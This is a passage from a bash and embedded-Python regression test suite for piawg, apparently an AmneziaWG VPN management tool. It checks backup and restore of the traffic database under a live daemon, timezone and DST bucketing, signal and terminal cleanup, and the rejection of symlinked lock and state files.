lb_rs_out=$(PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$B1_LB_DIR" "$PIAWG_BIN" -rs 1 -y)
echo "$lb_rs_out" | grep -q "PIAWG_LAN_BYPASS    : (empty) -> 192.168.55.0/24" || fail "L2: piawg -rs missing PIAWG_LAN_BYPASS diff line (got: $lb_rs_out)"
grep -q '^PIAWG_LAN_BYPASS="192.168.55.0/24"$' "$B1_LB_DIR/setupVars.conf" || fail "L2: restored setupVars.conf missing PIAWG_LAN_BYPASS"

# 32i. L3: -d/-l/-bk/-c help & unknown argument validation + completions/piawg dynamic backup dir
l3_dh=$(PIAWG_DIR="$TMP_ROOT/nonexistent_dir_l3" "$PIAWG_BIN" -d -h)
echo "$l3_dh" | grep -q "Usage: piawg -d" || fail "L3: piawg -d -h failed without server conf"
l3_lh=$(PIAWG_DIR="$TMP_ROOT/nonexistent_dir_l3" "$PIAWG_BIN" -l -h)
echo "$l3_lh" | grep -q "Usage: piawg -l" || fail "L3: piawg -l -h failed without server conf"
l3_ch=$(PIAWG_DIR="$TMP_ROOT/nonexistent_dir_l3" "$PIAWG_BIN" -c -h)
echo "$l3_ch" | grep -q "Usage: piawg -c" || fail "L3: piawg -c -h failed without server conf"
l3_bkh=$(PIAWG_DIR="$B1_LB_DIR" "$PIAWG_BIN" -bk -h)
echo "$l3_bkh" | grep -q "Usage: piawg -bk" || fail "L3: piawg -bk help failed"
for bad_cmd in "-d --bad" "-l --bad" "-c --bad"; do
  # shellcheck disable=SC2086
  if PIAWG_DIR="$B1_LB_DIR" "$PIAWG_BIN" $bad_cmd &>/dev/null; then
    fail "L3: piawg $bad_cmd should fail on unknown option"
  fi
done
if PIAWG_DIR="$B1_LB_DIR" "$PIAWG_BIN" -bk "" /etc &>/dev/null; then
  fail "L3: piawg -bk '' /etc bypassed extra argument rejection"
fi
bash -c '
  source "$1"
  COMP_WORDS=(piawg -d -)
  COMP_CWORD=2
  _piawg
  [[ " ${COMPREPLY[*]} " == *" -h "* ]] || exit 1
' _ "$ROOT_DIR/completions/piawg" || fail "L3: bash completion did not complete -h for piawg -d"

# 32j. L4: .gitignore & .dockerignore exclude __pycache__ / *.py[cod] and test suite leaves no bin/__pycache__
grep -q "__pycache__" "$ROOT_DIR/.gitignore" && grep -q '\*\.py\[cod\]' "$ROOT_DIR/.gitignore" || fail "L4: .gitignore missing __pycache__ / *.py[cod]"
grep -q "__pycache__" "$ROOT_DIR/.dockerignore" && grep -q '\*\.py\[cod\]' "$ROOT_DIR/.dockerignore" || fail "L4: .dockerignore missing __pycache__ / *.py[cod]"
[[ ! -d "$ROOT_DIR/bin/__pycache__" ]] || fail "L4: bin/__pycache__ was created during test suite execution"
pass "Batch 1 audit fixes (H1, H3, H4, H5, M1, M4, L1, L2, L3, L4)"

# 33. Batch 2 audit regression tests (H2, M2, M3, M5, M6)

# 33a. H2: Safe WAL traffic.db restore with active daemon, wiped-client non-resurrection, counter re-baselining & pre-v1.7 cleanup
B2_H2_DIR="$TMP_ROOT/b2_h2_restore"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$B2_H2_DIR" PIAWG_HOST="vpn.example.com" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$B2_H2_DIR" "$PIAWG_BIN" -a iphone -y >/dev/null
B2_IPHONE_PUB=$(cat "$B2_H2_DIR/keys/iphone_pub")
B2_CNT_FILE="$TMP_ROOT/b2_h2_counters.txt"
printf '%s\t500000\t5000000\n' "$B2_IPHONE_PUB" > "$B2_CNT_FILE"

B2_MOCK_BIN="$TMP_ROOT/b2_mock_bin"
mkdir -p "$B2_MOCK_BIN"
B2_AWG="$B2_MOCK_BIN/awg"
cat > "$B2_AWG" << EOF
#!/bin/bash
if [[ "\${1:-}" == "show" && "\${3:-}" == "transfer" ]]; then
  cat "$B2_CNT_FILE"
  exit 0
fi
if [[ "\${1:-}" == "syncconf" ]]; then
  exit 0
fi
exec "$MOCK_AWG" "\$@"
EOF
chmod +x "$B2_AWG"

cat > "$B2_MOCK_BIN/ip" << 'EOF'
#!/bin/bash
if [[ "${1:-}" == "link" && "${2:-}" == "show" ]]; then
  echo "2: ${3:-eth0}: <BROADCAST,UP,LOWER_UP> mtu 1500 state UNKNOWN"
  exit 0
fi
exit 0
EOF
chmod +x "$B2_MOCK_BIN/ip"

cat > "$B2_MOCK_BIN/awg-quick" << 'EOF'
#!/bin/bash
if [[ "${1:-}" == "strip" ]]; then
  cat "${2:-/dev/null}"
  exit 0
fi
exit 0
EOF
chmod +x "$B2_MOCK_BIN/awg-quick"

# Start live piawg-stat --daemon in background
"$ROOT_DIR/bin/piawg-stat" --daemon --dir "$B2_H2_DIR" --iface awg0 --conf "$B2_H2_DIR/awg0.conf" --awg "$B2_AWG" &
B2_DAEMON_PID=$!
for _w in $(seq 1 40); do
  [[ -f "$B2_H2_DIR/traffic.db" ]] && ls "$B2_H2_DIR"/.piawg-stat-live-*.json &>/dev/null && break
  sleep 0.05
done
[[ -f "$B2_H2_DIR/traffic.db" ]] || { kill "$B2_DAEMON_PID" 2>/dev/null || true; fail "H2: piawg-stat --daemon did not create traffic.db"; }

# Take backup while daemon is active (must exclude .piawg-stat-* dotfiles and include traffic.db)
PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$B2_H2_DIR" REAL_AWG="$B2_AWG" "$PIAWG_BIN" -bk >/dev/null
B2_BK1=$(find "$B2_H2_DIR/backups" -maxdepth 1 -name 'piawg-backup-*.tgz' | head -n 1)
[[ -n "$B2_BK1" ]] || { kill "$B2_DAEMON_PID" 2>/dev/null || true; fail "H2: piawg -bk failed under running daemon"; }
! tar -tzf "$B2_BK1" | grep -q '\.piawg-stat' || { kill "$B2_DAEMON_PID" 2>/dev/null || true; fail "H2/M6: backup tar leaked .piawg-stat runtime files"; }

# Add post-backup client 'wipedclient' and advance live awg counters (+4MB on iphone, +7.77MB on wipedclient)
PIAWG_DIR="$B2_H2_DIR" "$PIAWG_BIN" -a wipedclient -y >/dev/null
B2_WIPED_PUB=$(cat "$B2_H2_DIR/keys/wipedclient_pub")
printf '%s\t900000\t9000000\n%s\t777777\t7777777\n' "$B2_IPHONE_PUB" "$B2_WIPED_PUB" > "$B2_CNT_FILE"
"$ROOT_DIR/bin/piawg-stat" --flush-daemon --dir "$B2_H2_DIR" --iface awg0 --conf "$B2_H2_DIR/awg0.conf" --awg "$B2_AWG"
# Accumulate additional unflushed bytes in daemon memory before restore
printf '%s\t950000\t9500000\n%s\t888888\t8888888\n' "$B2_IPHONE_PUB" "$B2_WIPED_PUB" > "$B2_CNT_FILE"

# Hold a concurrent read-only SQLite connection open while running live restore (PIAWG_SKIP_SYNC=0)
python3 -B - "$PIAWG_BIN" "$B2_H2_DIR" "$B2_MOCK_BIN" "$B2_AWG" "$(basename "$B2_BK1")" "$B2_IPHONE_PUB" << 'PY' || { kill "$B2_DAEMON_PID" 2>/dev/null || true; fail "H2: live WAL restore failed integrity, resurrection, or re-baseline checks"; }
import os, sqlite3, subprocess, sys

piawg_bin, h2_dir, mock_bin, awg_bin, bk_name, iphone_pub = sys.argv[1:7]
db_path = os.path.join(h2_dir, "traffic.db")

ro_conn = sqlite3.connect(f"file:{db_path}?mode=ro", uri=True, timeout=5.0)
ro_before = ro_conn.execute("SELECT COUNT(*) FROM peer_state WHERE client='wipedclient'").fetchone()[0]
assert ro_before == 1, f"Expected wipedclient in DB before restore, got {ro_before}"

env = os.environ.copy()
env.update({
    "PATH": f"{mock_bin}:{env.get('PATH', '')}",
    "PIAWG_TEST_DOCKER": "1",
    "PIAWG_TEST_NET_MODE": "host",
    "PIAWG_NO_SUDO": "1",
    "PIAWG_SKIP_SYNC": "0",
    "PIAWG_DIR": h2_dir,
    "REAL_AWG": awg_bin,
    "AWG_QUICK": os.path.join(mock_bin, "awg-quick"),
})
res = subprocess.run([piawg_bin, "-rs", bk_name, "-y"], env=env, capture_output=True, text=True, timeout=15)
assert res.returncode == 0, f"piawg -rs failed ({res.returncode}): {res.stdout}\n{res.stderr}"

# Existing open reader must not suffer 'database disk image is malformed' and must see restored snapshot
chk_ro = ro_conn.execute("PRAGMA integrity_check").fetchone()[0]
assert chk_ro == "ok", f"Open RO reader saw corrupt DB after restore: {chk_ro}"
ro_conn.close()

conn = sqlite3.connect(db_path)
assert conn.execute("PRAGMA integrity_check").fetchone()[0] == "ok"
assert conn.execute("SELECT COUNT(*) FROM peer_state WHERE client='wipedclient'").fetchone()[0] == 0, "wipedclient resurrected in peer_state"
assert conn.execute("SELECT COUNT(*) FROM samples_5m WHERE client='wipedclient'").fetchone()[0] == 0, "wipedclient resurrected in samples_5m"
row = conn.execute("SELECT all_time_down_bytes, all_time_up_bytes, last_raw_rx, last_raw_tx FROM peer_state WHERE pubkey=?", (iphone_pub,)).fetchone()
# All-time totals restored to backup (5,000,000 / 500,000), while last_raw_* re-baselined to live awg (950,000 / 9,500,000)
assert row == (5000000, 500000, 950000, 9500000), f"Unexpected restored/re-baselined peer_state: {row}"
conn.close()
PY
wait "$B2_DAEMON_PID" 2>/dev/null || true
! kill -0 "$B2_DAEMON_PID" 2>/dev/null || { kill -9 "$B2_DAEMON_PID" 2>/dev/null || true; fail "H2: piawg -rs did not stop running piawg-stat --daemon"; }

# Post-restore poll of +100,000 Down must add only +100,000 (not re-count rolled-back post-backup bytes)
printf '%s\t960000\t9600000\n' "$B2_IPHONE_PUB" > "$B2_CNT_FILE"
"$ROOT_DIR/bin/piawg-stat" --poll-once --dir "$B2_H2_DIR" --iface awg0 --conf "$B2_H2_DIR/awg0.conf" --awg "$B2_AWG"
python3 -B - "$B2_H2_DIR/traffic.db" "$B2_IPHONE_PUB" << 'PY' || fail "H2: post-restore poll double-counted rolled-back bytes"
import sqlite3, sys
conn = sqlite3.connect(sys.argv[1])
row = conn.execute("SELECT all_time_down_bytes, all_time_up_bytes FROM peer_state WHERE pubkey=?", (sys.argv[2],)).fetchone()
assert row == (5100000, 510000), f"Expected (5100000, 510000) after +100k/+10k delta, got {row}"
conn.close()
PY

# Restoring a pre-v1.7 / uninitialized archive without traffic.db or .obfs_initialized cleans up stale files
python3 -B - "$B2_H2_DIR/backups/pre-v17.tgz" "$B2_H2_DIR/awg0.conf" "$B2_H2_DIR/setupVars.conf" << 'PY'
import io, sys, tarfile
tgz_path, conf_path, sv_path = sys.argv[1:4]
conf_b = open(conf_path, "rb").read()
sv_b = open(sv_path, "rb").read()
with tarfile.open(tgz_path, "w:gz") as tf:
    t1 = tarfile.TarInfo("amneziawg/awg0.conf"); t1.size = len(conf_b); tf.addfile(t1, io.BytesIO(conf_b))
    t2 = tarfile.TarInfo("amneziawg/setupVars.conf"); t2.size = len(sv_b); tf.addfile(t2, io.BytesIO(sv_b))
PY
[[ -f "$B2_H2_DIR/.obfs_initialized" && -f "$B2_H2_DIR/traffic.db" ]] || fail "H2: missing pre-restore marker/db"
PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_SKIP_SYNC=1 PIAWG_DIR="$B2_H2_DIR" REAL_AWG="$B2_AWG" "$PIAWG_BIN" -rs pre-v17.tgz -y -force >/dev/null
[[ ! -e "$B2_H2_DIR/traffic.db" && ! -e "$B2_H2_DIR/traffic.db-wal" && ! -e "$B2_H2_DIR/traffic.db-shm" ]] || fail "H2: restoring pre-v1.7 backup left stale traffic.db files behind"
[[ ! -e "$B2_H2_DIR/.obfs_initialized" ]] || fail "H2: restoring archive without .obfs_initialized left stale .obfs_initialized behind"

# 33b. M2: Local timezone & DST bucketing (Yearly Monday, Monthly 12h, DST Fall-Back, and legacy UTC row compatibility)
python3 -B - "$ROOT_DIR/bin/piawg-stat" "$TMP_ROOT/b2_m2_tz.db" << 'PY' || fail "M2: timezone/DST bucketing or legacy UTC backward compatibility failed"
import datetime, importlib.machinery, importlib.util, os, sqlite3, sys, time

stat_path, db_base = sys.argv[1:3]
loader = importlib.machinery.SourceFileLoader("piawg_stat_m2", stat_path)
spec = importlib.util.spec_from_loader(loader.name, loader)
mod = importlib.util.module_from_spec(spec)
loader.exec_module(mod)

orig_tz = os.environ.get("TZ")
try:
    for idx_tz, tz_name in enumerate(("America/Los_Angeles", "America/New_York", "Asia/Hong_Kong")):
        os.environ["TZ"] = tz_name
        time.tzset()
        db_path = f"{db_base}.{idx_tz}"
        conn = mod.open_db_rw(db_path)
        cur = conn.cursor()

        # Legacy UTC-bucketed row from prior Wednesday 2026-12-09 00:00 UTC (must remain readable & intact)
        leg_utc_ts = int(datetime.datetime(2026, 12, 9, 0, 0, 0, tzinfo=datetime.timezone.utc).timestamp())
        cur.execute(
            "INSERT INTO samples_1d (ts, client, down_bytes, up_bytes, duration_sec) VALUES (?, 'iphone', 2000000, 200000, 86400)",
            (leg_utc_ts,),
        )

        # Monday 2026-12-14 01:30 local -> must land in current ISO week (col 67), NOT previous week (col 66)
        mon_am = int(datetime.datetime(2026, 12, 14, 1, 30, 0).timestamp())
        mod.upsert_sample_rows(cur, mon_am, "iphone", 10_000_000, 1_000_000, 300, 8e6, 1e6, 10, 10)

        # Monday 2026-12-14 12:15 local -> must land in PM half-day bar (col 67 at 12:30), NOT AM bar (col 66)
        mon_pm = int(datetime.datetime(2026, 12, 14, 12, 15, 0).timestamp())
        mod.upsert_sample_rows(cur, mon_pm, "iphone", 5_000_000, 500_000, 300, 4e6, 5e5, 10, 10)
        conn.commit()

        now_ts = int(datetime.datetime(2026, 12, 14, 12, 30, 0).timestamp())
        local_now = datetime.datetime.fromtimestamp(now_ts)

        # Check Monthly (halfday_local): col 66 = Mon AM (10MB), col 67 = Mon PM (5MB)
        m_end = mod.floor_local_ts(local_now, "12h")
        m_start = m_end - 67 * 43200
        s_2h = mod.query_client_samples(conn, "samples_2h", "iphone", m_start - 7200)
        m_dn, _m_up, m_tot_dn, *_ = mod.bucket_series(
            s_2h, m_start, 43200, 68, 8, 0, 0, 300, None, 0.0, 0.0, now_ts, bucket_mode="halfday_local"
        )
        assert m_dn[66] == 10_000_000, f"{tz_name}: expected 10MB in Monthly col 66 (Mon AM), got {m_dn[66]}"
        assert m_dn[67] == 5_000_000, f"{tz_name}: expected 5MB in Monthly col 67 (Mon PM), got {m_dn[67]}"
        assert m_tot_dn == 15_000_000, f"{tz_name}: Monthly total mismatch: {m_tot_dn}"

        # Check Yearly (week_local): col 67 = current Monday week (10MB + 5MB = 15MB), legacy row in col 66 (2MB)
        curr_mon = (local_now - datetime.timedelta(days=local_now.weekday())).date()
        y_end = mod.floor_local_ts(local_now, "1w")
        y_start = y_end - 67 * 604800
        s_1d = mod.query_client_samples(conn, "samples_1d", "iphone", y_start - 86400)
        y_dn, _y_up, y_tot_dn, *_ = mod.bucket_series(
            s_1d, y_start, 604800, 68, 16, 0, 0, 300, None, 0.0, 0.0, now_ts, bucket_mode="week_local", anchor_date=curr_mon
        )
        assert y_dn[67] == 15_000_000, f"{tz_name}: Monday local traffic shifted out of Yearly col 67: col66={y_dn[66]}, col67={y_dn[67]}"
        assert y_dn[66] == 2_000_000, f"{tz_name}: legacy UTC row missing from Yearly col 66: {y_dn[66]}"
        assert y_tot_dn == 17_000_000, f"{tz_name}: Yearly total failed to combine legacy + local rows: {y_tot_dn}"
        conn.close()

    # DST Fall-Back test in America/Los_Angeles (2026-11-01: 01:00-01:59 occurs twice, 00:00 PDT -> 02:15 PST = 3.25 real hours)
    os.environ["TZ"] = "America/Los_Angeles"
    time.tzset()
    dst_db = f"{db_base}.dst"
    conn = mod.open_db_rw(dst_db)
    cur = conn.cursor()
    # 2026-11-01 08:30 UTC = 01:30 PDT (fold=0), 09:30 UTC = 01:30 PST (fold=1), 10:15 UTC = 02:15 PST
    t_fold0 = int(datetime.datetime(2026, 11, 1, 8, 30, 0, tzinfo=datetime.timezone.utc).timestamp())
    t_fold1 = int(datetime.datetime(2026, 11, 1, 9, 30, 0, tzinfo=datetime.timezone.utc).timestamp())
    t_0215  = int(datetime.datetime(2026, 11, 1, 10, 15, 0, tzinfo=datetime.timezone.utc).timestamp())
    mod.upsert_sample_rows(cur, t_fold0, "iphone", 1_000_000, 100_000, 300, 1e6, 1e5, 10, 10)
    mod.upsert_sample_rows(cur, t_fold1, "iphone", 2_000_000, 200_000, 300, 1e6, 1e5, 10, 10)
    mod.upsert_sample_rows(cur, t_0215,  "iphone", 4_000_000, 400_000, 300, 1e6, 1e5, 10, 10)
    conn.commit()

    local_dst = datetime.datetime.fromtimestamp(t_0215)
    w_end = mod.floor_local_ts(local_dst, "3h")
    w_start = w_end - 67 * 10800
    s_30m = mod.query_client_samples(conn, "samples_30m", "iphone", w_start)
    w_dn, _w_up, w_tot_dn, *_ = mod.bucket_series(
        s_30m, w_start, 10800, 68, 12, 0, 0, 300, None, 0.0, 0.0, t_0215
    )
    assert w_tot_dn == 7_000_000, f"DST Fall-Back dropped Weekly samples at 02:15 PST (got {w_tot_dn}, expected 7000000)"
    conn.close()
finally:
    if orig_tz is None:
        os.environ.pop("TZ", None)
    else:
        os.environ["TZ"] = orig_tz
    time.tzset()
PY

# 33c. M3: 5m boundary bucket attribution, SIGUSR1 --flush-daemon before -bk, and live_state peers_acc counter-reset protection
python3 -B - "$ROOT_DIR/bin/piawg-stat" "$TMP_ROOT/b2_m3.db" << 'PY' || fail "M3: boundary bucket attribution or peers_acc live delta calculation failed"
import importlib.machinery, importlib.util, sqlite3, sys

stat_path, db_path = sys.argv[1:3]
loader = importlib.machinery.SourceFileLoader("piawg_stat_m3", stat_path)
spec = importlib.util.spec_from_loader(loader.name, loader)
mod = importlib.util.module_from_spec(spec)
loader.exec_module(mod)

# 1. Boundary flush at T=1_765_800_300 for traffic collected in [1_765_800_000, 1_765_800_300) must write ts=1_765_800_000
t_prev_bucket = 1_765_800_000
t_boundary = t_prev_bucket + 300
acc = {
    "PUB1": {
        "client": "iphone",
        "down_bytes": 3_000_000,
        "up_bytes": 300_000,
        "max_down_bps": 2_400_000.0,
        "max_up_bps": 240_000.0,
        "active_down_sec": 10,
        "active_up_sec": 10,
        "last_raw_rx": 300_000,
        "last_raw_tx": 3_000_000,
        "elapsed": 300,
    }
}
mod.flush_accumulator(db_path, acc, now_ts=t_boundary, prune=False, sample_ts=t_prev_bucket)
conn = sqlite3.connect(db_path)
row_5m = conn.execute("SELECT ts, down_bytes, up_bytes FROM samples_5m WHERE client='iphone'").fetchone()
assert row_5m == (t_prev_bucket, 3_000_000, 300_000), f"Expected bucket ts={t_prev_bucket}, got {row_5m}"
peer_states = mod.load_peer_states_ro(conn)
conn.close()

# 2. Mid-window counter reset & peer -off with unflushed peers_acc in live_state
peers = [{"status": "enabled", "name": "iphone", "pubkey": "PUB1", "ip": "10.8.1.2"}]
live_state = {
    "ts": t_boundary + 120,
    "flush_seq": 1,
    "clients": {},
    "peers_acc": {
        "PUB1": {
            "client": "iphone",
            "down_bytes": 4_000_000,
            "up_bytes": 400_000,
            "last_raw_rx": 700_000,
            "last_raw_tx": 7_000_000,
            "elapsed": 120,
            "base_ts": t_boundary,
        }
    },
}
# Counter reset after daemon sampled 7MB -> live transfer now at 500KB Down / 50KB Up
d_reset = mod.compute_live_deltas(peers, {"PUB1": (50_000, 500_000)}, peer_states, t_boundary + 125, live_state=live_state)
assert d_reset["iphone"]["down"] == 4_500_000 and d_reset["iphone"]["up"] == 450_000, f"Lost pre-reset acc bytes: {d_reset}"

# Peer disabled (-off): missing from live transfer, peers_acc still preserves 4MB Down / 400KB Up
d_off = mod.compute_live_deltas(peers, {}, peer_states, t_boundary + 125, live_state=live_state)
assert d_off["iphone"]["down"] == 4_000_000 and d_off["iphone"]["up"] == 400_000, f"Lost disabled peer acc bytes: {d_off}"

# Once DB flushes at t_boundary + 130 (> base_ts), stale peers_acc must NOT be double-counted
peer_states["PUB1"]["last_ts"] = t_boundary + 130
peer_states["PUB1"]["last_raw_tx"] = 500_000
peer_states["PUB1"]["last_raw_rx"] = 50_000
d_post_flush = mod.compute_live_deltas(peers, {"PUB1": (60_000, 600_000)}, peer_states, t_boundary + 135, live_state=live_state)
assert d_post_flush["iphone"]["down"] == 100_000 and d_post_flush["iphone"]["up"] == 10_000, f"Double-counted stale peers_acc: {d_post_flush}"
PY

# Verify piawg -bk flushes a running daemon via SIGUSR1 before snapshotting traffic.db
B2_M3_DIR="$TMP_ROOT/b2_m3_bkflush"
PIAWG_ENTRYPOINT_INIT_ONLY=1 PIAWG_DIR="$B2_M3_DIR" PIAWG_HOST="vpn.example.com" REAL_AWG="$MOCK_AWG" "$ENTRYPOINT_BIN" >/dev/null
PIAWG_DIR="$B2_M3_DIR" "$PIAWG_BIN" -a pad1 -y >/dev/null
B2_PAD_PUB=$(cat "$B2_M3_DIR/keys/pad1_pub")
B2_M3_CNT="$TMP_ROOT/b2_m3_cnt.txt"
printf '%s\t0\t0\n' "$B2_PAD_PUB" > "$B2_M3_CNT"
B2_M3_AWG="$TMP_ROOT/b2_m3_awg"
cat > "$B2_M3_AWG" << EOF
#!/bin/bash
if [[ "\${1:-}" == "show" && "\${3:-}" == "transfer" ]]; then
  cat "$B2_M3_CNT"
  exit 0
fi
exec "$MOCK_AWG" "\$@"
EOF
chmod +x "$B2_M3_AWG"

"$ROOT_DIR/bin/piawg-stat" --daemon --dir "$B2_M3_DIR" --iface awg0 --conf "$B2_M3_DIR/awg0.conf" --awg "$B2_M3_AWG" &
B2_M3_PID=$!
for _w in $(seq 1 40); do
  ls "$B2_M3_DIR"/.piawg-stat-daemon-*.pid &>/dev/null && break
  sleep 0.05
done
# Immediately bump transfer to +2.5MB Down / +250KB Up and run piawg -bk without waiting 5 minutes
printf '%s\t250000\t2500000\n' "$B2_PAD_PUB" > "$B2_M3_CNT"
PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_DIR="$B2_M3_DIR" REAL_AWG="$B2_M3_AWG" "$PIAWG_BIN" -bk >/dev/null
"$ROOT_DIR/bin/piawg-stat" --stop-daemon --dir "$B2_M3_DIR"
wait "$B2_M3_PID" 2>/dev/null || true

B2_M3_BK=$(find "$B2_M3_DIR/backups" -maxdepth 1 -name 'piawg-backup-*.tgz' | head -n 1)
python3 -B - "$B2_M3_BK" "$TMP_ROOT/b2_m3_extracted.db" "$B2_PAD_PUB" << 'PY' || fail "M3: piawg -bk did not flush live daemon traffic into archived traffic.db"
import sqlite3, sys, tarfile
tgz_path, out_db, pub = sys.argv[1:4]
with tarfile.open(tgz_path, "r:gz") as tf:
    member = next(m for m in tf.getmembers() if m.name.endswith("traffic.db"))
    with open(out_db, "wb") as f:
        f.write(tf.extractfile(member).read())
conn = sqlite3.connect(out_db)
row = conn.execute("SELECT all_time_down_bytes, all_time_up_bytes FROM peer_state WHERE pubkey=?", (pub,)).fetchone()
assert row == (2500000, 250000), f"Expected flushed (2500000, 250000) in backup traffic.db, got {row}"
conn.close()
PY

# 33d. M5: BrokenPipeError / SIGPIPE silence when piped and PTY SIGHUP ECHOCTL + cursor restoration
python3 -B - "$PIAWG_BIN" "$STAT_DIR" "$STAT_AWG" "$ROOT_DIR/bin/piawg-stat" << 'PY' || fail "M5: SIGPIPE/BrokenPipeError handling or SIGHUP TTY cleanup failed"
import os, pty, select, signal, subprocess, sys, termios, time

piawg_bin, stat_dir, stat_awg, stat_bin = sys.argv[1:5]
env = os.environ.copy()
env.update({"PIAWG_NO_SUDO": "1", "PIAWG_DIR": stat_dir, "REAL_AWG": stat_awg, "NO_COLOR": "1"})

# 1. Pipe -stat, -stat awg0, and -stat -live into early-closing reader -> exit 0, empty stderr (no BrokenPipeError traceback)
for args in (["-stat"], ["-stat", "awg0"], ["-stat", "-live"]):
    r_fd, w_fd = os.pipe()
    proc = subprocess.Popen([piawg_bin] + args, stdout=w_fd, stderr=subprocess.PIPE, env=env)
    os.close(w_fd)
    _first = os.read(r_fd, 64)
    os.close(r_fd)
    _, err_bytes = proc.communicate(timeout=10)
    err_txt = err_bytes.decode("utf-8", errors="replace")
    assert "Traceback" not in err_txt and "BrokenPipeError" not in err_txt, f"BrokenPipe traceback on {args}: {err_txt}"
    assert proc.returncode == 0, f"Expected clean exit 0 on closed pipe for {args}, got {proc.returncode} ({err_txt})"

# 2. PTY SIGHUP during -stat -live restores ECHOCTL termios flag and emits cursor-show (\033[?25h)
m_fd, s_fd = pty.openpty()
if hasattr(termios, "ECHOCTL"):
    attrs = termios.tcgetattr(s_fd)
    attrs[3] |= termios.ECHOCTL
    termios.tcsetattr(s_fd, termios.TCSANOW, attrs)

pty_env = os.environ.copy()
pty_env.pop("NO_COLOR", None)
proc = subprocess.Popen(
    [stat_bin, "--dir", stat_dir, "--iface", "awg0", "--awg", stat_awg, "-live"],
    stdin=s_fd, stdout=s_fd, stderr=s_fd, env=pty_env, close_fds=True,
)
buf = b""
deadline = time.monotonic() + 8.0
sent_hup = False
while time.monotonic() < deadline:
    r, _, _ = select.select([m_fd], [], [], 0.1)
    if r:
        try:
            chunk = os.read(m_fd, 4096)
        except OSError:
            break
        if not chunk:
            break
        buf += chunk
        if not sent_hup and b"\033[?25l" in buf and b"Live Bandwidth Monitor" in buf:
            proc.send_signal(signal.SIGHUP)
            sent_hup = True
    if sent_hup and proc.poll() is not None:
        # Drain remaining output
        while True:
            r2, _, _ = select.select([m_fd], [], [], 0.05)
            if not r2:
                break
            try:
                c2 = os.read(m_fd, 4096)
                if not c2:
                    break
                buf += c2
            except OSError:
                break
        break

proc.wait(timeout=5)
assert sent_hup, "Never observed initial -live frame before timeout"
assert b"\033[?25h" in buf, f"SIGHUP did not restore cursor visibility (\\033[?25h): {buf!r}"
if hasattr(termios, "ECHOCTL"):
    post_attrs = termios.tcgetattr(s_fd)
    assert (post_attrs[3] & termios.ECHOCTL) != 0, "SIGHUP left ECHOCTL disabled on TTY"
os.close(s_fd)
os.close(m_fd)
PY

# 33e. M6: Private 0600 live_state file, symlink rejection on live_state & RELOAD_LOCK, and non-/tmp default RELOAD_LOCK
python3 -B - "$ROOT_DIR/bin/piawg-stat" "$B2_M3_DIR/traffic.db" << 'PY' || fail "M6: live_state permissions or symlink rejection failed"
import importlib.machinery, importlib.util, os, stat, sys

stat_path, db_path = sys.argv[1:3]
loader = importlib.machinery.SourceFileLoader("piawg_stat_m6", stat_path)
spec = importlib.util.spec_from_loader(loader.name, loader)
mod = importlib.util.module_from_spec(spec)
loader.exec_module(mod)

mod.write_live_state(db_path, 1234567890, {"pad1": {"cur_down_bps": 100.0}})
lsp = mod.live_state_path(db_path)
expected_dirs = ("/run", os.path.dirname(os.path.abspath(db_path)))
assert os.path.dirname(lsp) in expected_dirs and os.path.dirname(lsp) != "/tmp", f"live_state_path unexpectedly used world-writable /tmp: {lsp}"
mode = stat.S_IMODE(os.lstat(lsp).st_mode)
assert mode == 0o600, f"Expected 0600 on live_state file {lsp}, got {oct(mode)}"
assert mod.read_live_state(db_path)["ts"] == 1234567890

# Replace live_state file with symlink -> read_live_state must refuse to follow it
os.unlink(lsp)
target_json = db_path + ".fake.json"
with open(target_json, "w") as f:
    f.write('{"ts": 9999999999, "clients": {}}')
os.symlink(target_json, lsp)
assert mod.read_live_state(db_path) is None, "read_live_state followed a symlink!"
os.unlink(lsp)
os.unlink(target_json)
PY

! grep -q 'RELOAD_LOCK=.*"/tmp/piawg.reloading"' "$PIAWG_BIN" "$ENTRYPOINT_BIN" || fail "M6: hardcoded /tmp/piawg.reloading still present"
SYM_RL_TARGET="$TMP_ROOT/reload_symlink_victim"
echo "ORIGINAL" > "$SYM_RL_TARGET"
SYM_RL_LOCK="$TMP_ROOT/sym.reloading"
ln -s "$SYM_RL_TARGET" "$SYM_RL_LOCK"
if PIAWG_RELOAD_LOCK="$SYM_RL_LOCK" PIAWG_TEST_DOCKER=1 PIAWG_TEST_NET_MODE="host" PIAWG_SKIP_SYNC=1 PIAWG_DIR="$B2_M3_DIR" REAL_AWG="$B2_M3_AWG" "$PIAWG_BIN" -rs 1 -y &>/dev/null; then
  fail "M6: piawg -rs succeeded despite symlinked PIAWG_RELOAD_LOCK"
fi
[[ "$(cat "$SYM_RL_TARGET")" == "ORIGINAL" ]] || fail "M6: symlinked PIAWG_RELOAD_LOCK overwrote victim file"
rm -f "$SYM_RL_LOCK" "$SYM_RL_TARGET"

[[ ! -d "$ROOT_DIR/bin/__pycache__" ]] || fail "L4/Batch2: bin/__pycache__ was created during test suite execution"
pass "Batch 2 audit fixes (H2, M2, M3, M5, M6)"

echo ""
echo "ALL DOCKER TESTS PASSED!"
